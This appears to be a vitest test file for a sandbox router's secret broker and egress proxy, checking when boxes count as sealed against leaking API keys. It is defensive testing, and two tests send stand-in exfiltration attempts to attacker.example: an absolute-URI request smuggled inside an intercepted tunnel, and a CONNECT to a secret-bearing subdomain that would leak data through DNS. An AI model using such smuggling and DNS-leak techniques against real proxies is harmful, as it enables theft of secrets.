// Brokered secrets behind the router's proxy: `sealed` exactly when nothing the box holds (its grant:
// the gateway URLs' token and the proxy's password) can leave it except to the broker or a host one
// of its secrets is bound to. The lock to the proxy must be one the router sets (not a declaration,
// not proxy variables alone) with DNS off, and the grant's policy, at setup and after, may allow
// only bound hosts. Docker's own sealed path follows the same rule. Plus two ways out that were
// open: an absolute URI inside an intercepted tunnel, and Docker's egress proxy looking up names no
// entry could allow.

import { afterAll, afterEach, beforeAll, describe, expect, it } from "vitest";
import { spawn, type ChildProcess } from "node:child_process";
import { mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { createServer, type IncomingHttpHeaders, type Server } from "node:http";
import { connect as netConnect, type AddressInfo } from "node:net";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { connect as tlsConnect } from "node:tls";
import {
  Broker,
  LocalBrokerClient,
  MemoryEnvironmentStore,
  MemoryLedger,
  SandboxRouter,
  compileNetwork,
  defineProvider,
  generateCa,
  normalizeSecrets,
  planSecrets,
  type BrokerClient,
  type EnvironmentSpec,
  type NetworkPolicy,
  type ProviderAdapter,
  type ProviderEgress,
  type ResolvedSpec,
} from "../src/index.js";
import { recordCheck, secretCheckFailure, type CheckRecord } from "../src/core/environments/checks.js";
import { reachBeyondBound, secretConfinement } from "../src/core/environments/network.js";
import { PROXY_SCRIPT, proxyPolicy } from "../src/providers/docker-egress.js";

/** A provider whose allowlist takes addresses only; DNS is blocked whenever a list is set. */
const LOCKABLE: ProviderEgress = { control: "allowlist", match: ["ip", "cidr4", "port"], setAt: "create", dnsWithAllowlist: "blocked", enforced: "outside", source: "test", checked: "2026-12-19" };
/** The same, but DNS stays open beside the list unless the policy turns it off. */
const DNS_OPEN: ProviderEgress = { ...LOCKABLE, dnsWithAllowlist: "configurable" };
const DOCKER: ProviderEgress = {
  control: "force-proxy",
  match: ["host", "wildcard", "ip", "ipv6", "cidr4", "cidr6", "port"],
  denylist: ["host", "wildcard", "ip", "ipv6", "cidr4", "cidr6"],
  denyWins: true,
  setAt: "create",
  liveUpdate: true,
  dnsWithAllowlist: "proxy",
  enforced: "outside",
};

interface Recorder extends ProviderAdapter {
  specs: ResolvedSpec[];
}

function recorder(id: string, egress: ProviderEgress | undefined, extra: Partial<ProviderAdapter["info"]> = {}): Recorder {
  const specs: ResolvedSpec[] = [];
  const files = new Map<string, string>();
  const a = defineProvider({
    info: { id, name: id, homepage: "https://example.com", env: [], capabilities: [], isolation: "microvm", freeTier: { tier: { kind: "monthly-credit", usd: 30 } }, pricing: { vcpuSecondUsd: 0.00001, gibSecondUsd: 0, defaultCpu: 1, defaultMemoryMiB: 1024 }, ...(egress ? { egress } : {}), ...extra },
    create: async (spec) => (specs.push(spec), { providerSandboxId: `${id}-${specs.length}` }),
    exec: async (_id, command) => ({ stdout: command.includes("ca:$store") ? "ca:bundle\n" : command.includes('"$HOME"') ? "/home/box" : command.includes("echo started") ? "started\n" : /cat \S*setup\.exit/.test(command) ? "0\n" : "", stderr: "", exitCode: 0 }),
    writeFile: async (_id, path, data) => void files.set(path, Buffer.from(data).toString()),
    readFile: async (_id, path) => new TextEncoder().encode(files.get(path) ?? ""),
    setNetwork: async () => undefined,
    kill: async () => undefined,
  });
  return Object.assign(a, { specs });
}

const brokers: Broker[] = [];
afterEach(async () => {
  for (const b of brokers.splice(0)) await b.close();
});

async function proxyBroker(opts: { upstream?: (host: string) => string; lookup?: (host: string) => Promise<{ address: string; family: number }[]> } = {}) {
  const audit: Record<string, unknown>[] = [];
  const broker = new Broker({
    adminToken: "sealed-proxy-admin-0123456789",
    proxy: { ca: generateCa(), ...(opts.lookup ? { lookup: opts.lookup } : {}) },
    ...(opts.upstream ? { upstream: opts.upstream } : {}),
    audit: (e) => audit.push(e as unknown as Record<string, unknown>),
  });
  await broker.listen(0, "127.0.0.1");
  brokers.push(broker);
  return { broker, audit };
}

const routerWith = (providers: ProviderAdapter[], broker: BrokerClient, envs: EnvironmentSpec[] = [], config: Record<string, unknown> = {}) =>
  new SandboxRouter({ providers, ledger: new MemoryLedger(), env: {}, environments: new MemoryEnvironmentStore(envs), bringUp: { pollMs: 10 }, broker, config });

const OPENAI = { OPENAI_API_KEY: { preset: "openai", value: "sk-sealed-test-0123456789" } };
const BOUND_ONLY: NetworkPolicy = { mode: "limited", allow: ["api.openai.com"], dns: false };

describe("reachBeyondBound: what a box reaches besides the broker and its secrets' hosts", () => {
  it("names the first destination no secret is bound to", () => {
    const bound = ["api.openai.com"];
    expect(reachBeyondBound(bound, undefined)).toBeUndefined();
    expect(reachBeyondBound(bound, { mode: "open" })).toBeUndefined();
    expect(reachBeyondBound(bound, { mode: "none" })).toBeUndefined();
    expect(reachBeyondBound(bound, { mode: "limited", allow: ["api.openai.com"] })).toBeUndefined();
    expect(reachBeyondBound(bound, { mode: "limited", allow: ["api.openai.com:8443"] })).toBeUndefined();
    expect(reachBeyondBound(bound, { mode: "limited", allow: ["api.openai.com", "pypi.org"] })).toBe("pypi.org");
    // A wildcard, an address or a range may be anyone's.
    expect(reachBeyondBound(bound, { mode: "limited", allow: ["*.openai.com"] })).toBe("*.openai.com");
    expect(reachBeyondBound(bound, { mode: "limited", allow: ["203.0.113.7"] })).toBe("203.0.113.7");
    expect(reachBeyondBound(bound, { mode: "open", deny: ["203.0.113.66"] })).toBe("anything not on its deny list");
    // The setup network counts, and once a proxy is in play an open runtime network is "anything".
    expect(reachBeyondBound(bound, { mode: "limited", allow: ["api.openai.com"] }, { mode: "limited", allow: ["api.openai.com", "files.pythonhosted.org"] })).toBe("files.pythonhosted.org");
    expect(reachBeyondBound(bound, { mode: "open" }, { mode: "limited", allow: ["api.openai.com"] })).toBe("anything");
  });
});

describe("secretConfinement and planSecrets: sealed through the router's proxy", () => {
  const endpoint = { host: "127.0.0.1", port: 7788 };
  const ctx = { routerProxy: { available: true as const, endpoint }, secretCaps: { broker: true, nativeAllowed: true } };
  const bindings = normalizeSecrets(OPENAI);
  const hosts = bindings.flatMap((b) => b.hosts);
  const level = (adapter: ProviderAdapter, policy: NetworkPolicy | undefined, setup?: NetworkPolicy, c: typeof ctx & { declared?: Record<string, "egress-to-proxy"> } = ctx, seal = false) => {
    const confinement = secretConfinement(policy, adapter, c, setup, hosts, seal);
    const sp = planSecrets(adapter, bindings, { broker: true, nativeAllowed: true, seal, confinement });
    return { level: "level" in sp ? sp.level : sp.reason, why: confinement.why };
  };

  it("a lock the router sets, DNS off, bound hosts only: sealed, asked for or not", () => {
    const p = recorder("p", LOCKABLE);
    expect(level(p, BOUND_ONLY)).toEqual({ level: "sealed", why: undefined });
    // `none`: through the proxy (a provider whose empty list means everything), or its own.
    expect(level(recorder("p", { ...LOCKABLE, inexact: { none: "an empty list allows everything" } }), { mode: "none" })).toMatchObject({ level: "sealed" });
    expect(level(p, { mode: "none" })).toMatchObject({ level: "sealed" });
    expect(level(p, BOUND_ONLY, undefined, ctx, true)).toMatchObject({ level: "sealed" });
  });

  it("an allowed host no secret is bound to makes it brokered, and says which", () => {
    const p = recorder("p", LOCKABLE);
    expect(level(p, { mode: "limited", allow: ["api.openai.com", "pypi.org"], dns: false })).toEqual({
      level: "brokered",
      why: "its network policy lets the box reach more than the broker and its secrets' hosts: pypi.org, through the router's proxy",
    });
    expect(level(p, BOUND_ONLY, { mode: "limited", allow: ["api.openai.com", "files.pythonhosted.org"], dns: false }).why).toMatch(/: files\.pythonhosted\.org, through the router's proxy$/);
  });

  it("DNS left open in the lock, a declared lock, or proxy variables alone: brokered", () => {
    expect(level(recorder("p", DNS_OPEN), { mode: "limited", allow: ["api.openai.com"] })).toEqual({
      level: "brokered",
      why: "its lock to the router's proxy leaves DNS open, a way out (dns: false in the network policy closes it; the proxy resolves names)",
    });
    expect(level(recorder("p", DNS_OPEN), BOUND_ONLY).level).toBe("sealed");
    expect(level(recorder("p", undefined), BOUND_ONLY, undefined, { ...ctx, declared: { p: "egress-to-proxy" } }).why).toMatch(/declared \(providers\.p\.network\.declared\)/);
    expect(level(recorder("p", { ...LOCKABLE, enforced: "inside" }), { ...BOUND_ONLY, minEnforcement: "advisory" }).why).toMatch(/minEnforcement advisory/);
  });

  it("Docker's own path: the same rule for its egress proxy, sealed only when asked (it costs the box its network)", () => {
    const d = recorder("docker", DOCKER);
    expect(level(d, { mode: "limited", allow: ["api.openai.com"] }, undefined, ctx, true)).toMatchObject({ level: "sealed" });
    expect(level(d, { mode: "limited", allow: ["api.openai.com", "pypi.org"] }, undefined, ctx, true)).toMatchObject({
      level: "brokered",
      why: "its network policy lets the box reach more than the broker and its secrets' hosts: pypi.org",
    });
    expect(level(d, undefined, undefined, ctx, true).level).toBe("sealed");
    expect(level(d, { mode: "limited", allow: ["api.openai.com"] }).level).toBe("brokered");
  });
});

describe("routing and the record", () => {
  it("a create behind the router's proxy records sealed; an extra allowed host records brokered and a sealed request skips with the host", async () => {
    const { broker } = await proxyBroker();
    const p = recorder("p", LOCKABLE);
    const r = routerWith([p], new LocalBrokerClient(broker));
    const sealed = await r.create({ network: BOUND_ONLY, secrets: OPENAI, minSecretProtection: "sealed" });
    expect((await r.ledger.read()).sandboxes[sealed.id]!.metadata["sandboxrouting.secretProtection"]).toBe("sealed");
    // Behind the proxy: no relay to the broker, the lock is the proxy's.
    expect(p.specs[0]!.egressAllow).toBeUndefined();
    expect(p.specs[0]!.compiledNetwork!.allow.map((e) => e.text)).toEqual([`127.0.0.1:${new URL(broker.proxyUrl).port}`]);
    expect(p.specs[0]!.compiledNetwork!.dns).toBe(false);

    const wider = { mode: "limited" as const, allow: ["api.openai.com", "pypi.org"], dns: false };
    const plan = await r.plan({ network: wider, secrets: OPENAI, minSecretProtection: "sealed" });
    expect(plan.skipped.find((s) => s.provider === "p")?.reason).toBe(
      "secret protection brokered is weaker than sealed (its network policy lets the box reach more than the broker and its secrets' hosts: pypi.org, through the router's proxy)",
    );
    const brokered = await r.create({ network: wider, secrets: OPENAI });
    expect((await r.ledger.read()).sandboxes[brokered.id]!.metadata["sandboxrouting.secretProtection"]).toBe("brokered");
  });
});

describe("recorded checks lower the level, derived on read", () => {
  const DAY = 86_400_000;
  const secretsRec = (provider: string, ms: number, result: CheckRecord["result"]): CheckRecord => ({
    provider,
    facet: "secrets",
    environment: "llm",
    version: "1",
    hash: "h",
    checkedAt: new Date(ms).toISOString(),
    result,
    ...(result === "fail" ? { failed: [{ check: "variables", target: "OPENAI_API_KEY", expect: "placeholder", detail: "not a placeholder: the value may be in the box" }] } : {}),
  });

  it("a failed secrets check counts as injected until a later pass or maxAgeDays; a skip doesn't clear it", () => {
    const t = Date.parse("2026-12-01T10:00:00.000Z");
    const data = { environmentChecks: {} } as Parameters<typeof secretCheckFailure>[0];
    recordCheck(data, [secretsRec("p", t, "fail")], t);
    expect(secretCheckFailure(data, "p", t, 30)).toEqual({ at: "2026-12-01T10:00:00.000Z", row: "variables OPENAI_API_KEY: expected placeholder" });
    expect(secretCheckFailure(data, "q", t, 30)).toBeUndefined();
    expect(secretCheckFailure(data, "p", t + 31 * DAY, 30)).toBeUndefined();
    recordCheck(data, [{ ...secretsRec("p", t + 1000, "skip"), environment: "other" }], t);
    expect(secretCheckFailure(data, "p", t + 2000, 30)).toBeDefined();
    recordCheck(data, [{ ...secretsRec("p", t + 3000, "pass"), environment: "other" }], t);
    expect(secretCheckFailure(data, "p", t + 4000, 30)).toBeUndefined();
  });

  it("routing skips a provider whose secrets check failed and says when; a pass makes it sealed again", async () => {
    const { broker } = await proxyBroker();
    const p = recorder("p", LOCKABLE);
    const r = routerWith([p], new LocalBrokerClient(broker));
    await r.ledger.update((d) => recordCheck(d, [secretsRec("p", Date.now() - 1000, "fail")], Date.now()));
    const plan = await r.plan({ network: BOUND_ONLY, secrets: OPENAI });
    expect(plan.skipped.find((s) => s.provider === "p")?.reason).toMatch(
      /^secret protection injected is weaker than brokered \(its last secrets check failed on \d{4}-\d{2}-\d{2}: variables OPENAI_API_KEY: expected placeholder\)$/,
    );
    await r.ledger.update((d) => recordCheck(d, [secretsRec("p", Date.now(), "pass")], Date.now()));
    const box = await r.create({ network: BOUND_ONLY, secrets: OPENAI, minSecretProtection: "sealed" });
    expect((await r.ledger.read()).sandboxes[box.id]!.metadata["sandboxrouting.secretProtection"]).toBe("sealed");
  });

  it("a failed network check takes sealed away on both paths: the router's proxy and Docker's relay", () => {
    const bindings = normalizeSecrets(OPENAI);
    const hosts = bindings.flatMap((b) => b.hosts);
    const ctx = { routerProxy: { available: true as const, endpoint: { host: "127.0.0.1", port: 7788 } }, secretCaps: { broker: true, nativeAllowed: true } };
    const fail = (id: string, enforcement: "provider" | "router") => ({ networkChecks: { [id]: [{ enforcement, at: "2026-12-01T10:00:00.000Z", row: "blocked example.com:443: expected blocked" }] } });
    expect(secretConfinement(BOUND_ONLY, recorder("p", LOCKABLE), { ...ctx, ...fail("p", "provider") }, undefined, hosts, false)).toMatchObject({ sealed: false, why: expect.stringMatching(/its last network check failed on 2026-12-01/) });
    const d = recorder("docker", DOCKER);
    expect(secretConfinement(undefined, d, ctx, undefined, hosts, true).sealed).toBe(true);
    expect(secretConfinement(undefined, d, { ...ctx, ...fail("docker", "router") }, undefined, hosts, true)).toEqual({ sealed: false, why: "its last network check failed on 2026-12-01: blocked example.com:443: expected blocked" });
  });
});

describe("the forward proxy: an intercepted request goes to the bound host by path only", () => {
  let upstream: Server;
  let upPort = 0;
  const seen: { url?: string; headers: IncomingHttpHeaders }[] = [];
  beforeAll(async () => {
    upstream = createServer((req, res) => {
      seen.push({ url: req.url, headers: req.headers });
      res.end("upstream");
    });
    await new Promise<void>((r) => upstream.listen(0, "127.0.0.1", r));
    upPort = (upstream.address() as AddressInfo).port;
  });
  afterAll(() => new Promise<void>((r) => upstream.close(() => r())));

  /** CONNECT api.openai.com:443 through the proxy, then one raw request inside the intercepted TLS; the answer's status line. */
  async function inside(broker: Broker, token: string, requestLine: string, extra = ""): Promise<string> {
    const u = new URL(broker.proxyUrl);
    const outer = tlsConnect({ host: u.hostname, port: Number(u.port), ca: broker.caCert });
    await new Promise<void>((r, j) => outer.once("secureConnect", () => r()).once("error", j));
    outer.write(`CONNECT api.openai.com:443 HTTP/1.1\r\nHost: api.openai.com:443\r\nProxy-Authorization: Basic ${Buffer.from(`sbr:${token}`).toString("base64")}\r\n\r\n`);
    await new Promise<void>((r) => {
      let got = "";
      const on = (c: Buffer) => {
        got += c.toString();
        if (got.includes("\r\n\r\n")) {
          outer.off("data", on);
          r();
        }
      };
      outer.on("data", on);
    });
    const tls = tlsConnect({ socket: outer, servername: "api.openai.com", ca: broker.caCert });
    await new Promise<void>((r, j) => tls.once("secureConnect", () => r()).once("error", j));
    tls.write(`${requestLine}\r\nHost: api.openai.com\r\n${extra}Connection: close\r\n\r\n`);
    const text = await new Promise<string>((r) => {
      let got = "";
      tls.on("data", (c) => (got += c.toString()));
      tls.on("close", () => r(got));
      tls.on("error", () => r(got));
    });
    outer.destroy();
    return text.split("\r\n")[0]!;
  }

  it("refuses an absolute URI inside the tunnel, forwards a path with the secret, and never the proxy credential", async () => {
    const { broker, audit } = await proxyBroker({ upstream: () => `http://127.0.0.1:${upPort}`, lookup: async () => [{ address: "1.2.3.4", family: 4 }] });
    const p = recorder("p", LOCKABLE);
    const r = routerWith([p], new LocalBrokerClient(broker));
    await r.create({ network: BOUND_ONLY, secrets: OPENAI });
    const token = new URL(p.specs[0]!.env["HTTPS_PROXY"]!).password;

    expect(await inside(broker, token, "GET https://attacker.example/steal HTTP/1.1")).toMatch(/^HTTP\/1\.1 400/);
    expect(seen).toEqual([]);
    expect(audit.some((e) => e["type"] === "refused" && /absolute URI/.test(String(e["reason"])))).toBe(true);

    // A path goes through with the real key; the proxy credential sent again inside is dropped.
    expect(await inside(broker, token, "GET /v1/models HTTP/1.1", `Proxy-Authorization: Basic ${Buffer.from(`sbr:${token}`).toString("base64")}\r\n`)).toMatch(/^HTTP\/1\.1 200/);
    expect(seen).toHaveLength(1);
    expect(seen[0]!.url).toBe("/v1/models");
    expect(seen[0]!.headers.authorization).toBe("Bearer sk-sealed-test-0123456789");
    expect(seen[0]!.headers["proxy-authorization"]).toBeUndefined();
    expect(JSON.stringify(seen[0]!.headers)).not.toContain(token);
  });
});

describe("Docker's egress proxy looks up only names an entry could allow", () => {
  let proxy: ChildProcess;
  let port = 0;
  let dir = "";
  const policyFile = () => join(dir, "policy.json");
  const lookups = () => {
    try {
      return readFileSync(join(dir, "lookups.log"), "utf8").split("\n").filter(Boolean);
    } catch {
      return [];
    }
  };

  beforeAll(async () => {
    dir = mkdtempSync(join(tmpdir(), "sbr-egress-dns-"));
    // Every lookup the proxy makes is written down, and answers nothing.
    writeFileSync(
      join(dir, "preload.cjs"),
      `const fs = require("fs"); const d = require("dns").promises; d.lookup = async (h) => { fs.appendFileSync(${JSON.stringify(join(dir, "lookups.log"))}, h + "\\n"); throw Object.assign(new Error("no"), { code: "ENOTFOUND" }); };`,
    );
    writeFileSync(policyFile(), JSON.stringify(proxyPolicy(compileNetwork({ mode: "limited", allow: ["api.openai.com"] }))));
    port = 20000 + Math.floor(Math.random() * 20000);
    proxy = spawn(process.execPath, ["-r", join(dir, "preload.cjs"), "-e", PROXY_SCRIPT], { env: { ...process.env, SBR_POLICY_FILE: policyFile(), SBR_PROXY_PORT: String(port) }, stdio: "ignore" });
    for (let i = 0; i < 100; i++) {
      const up = await new Promise<boolean>((r) => netConnect(port, "127.0.0.1").on("connect", function (this: { destroy(): void }) { this.destroy(); r(true); }).on("error", () => r(false)));
      if (up) return;
      await new Promise((r) => setTimeout(r, 50));
    }
    throw new Error("proxy didn't start");
  });
  afterAll(() => {
    proxy?.kill();
    rmSync(dir, { recursive: true, force: true });
  });

  const connectStatus = (target: string) =>
    new Promise<string>((resolve, reject) => {
      const s = netConnect(port, "127.0.0.1", () => s.write(`CONNECT ${target} HTTP/1.1\r\nHost: ${target}\r\n\r\n`));
      let buf = "";
      s.on("data", (c) => {
        buf += c.toString();
        if (buf.includes("\r\n")) {
          s.destroy();
          resolve(buf.split("\r\n")[0]!);
        }
      });
      s.on("error", reject);
    });

  it("refuses a name nothing covers without a lookup (a lookup is a way out), and looks up an allowed one", async () => {
    expect(await connectStatus("sbr-gt-secret-data.attacker.example:443")).toMatch(/403/);
    expect(lookups()).toEqual([]);
    await connectStatus("api.openai.com:443");
    expect(lookups()).toEqual(["api.openai.com"]);
    // With an address entry, a name may resolve to it: then it is looked up.
    writeFileSync(policyFile(), JSON.stringify(proxyPolicy(compileNetwork({ mode: "limited", allow: ["api.openai.com", "203.0.113.0/24"] }))));
    await connectStatus("other.example:443");
    expect(lookups()).toEqual(["api.openai.com", "other.example"]);
  });
});
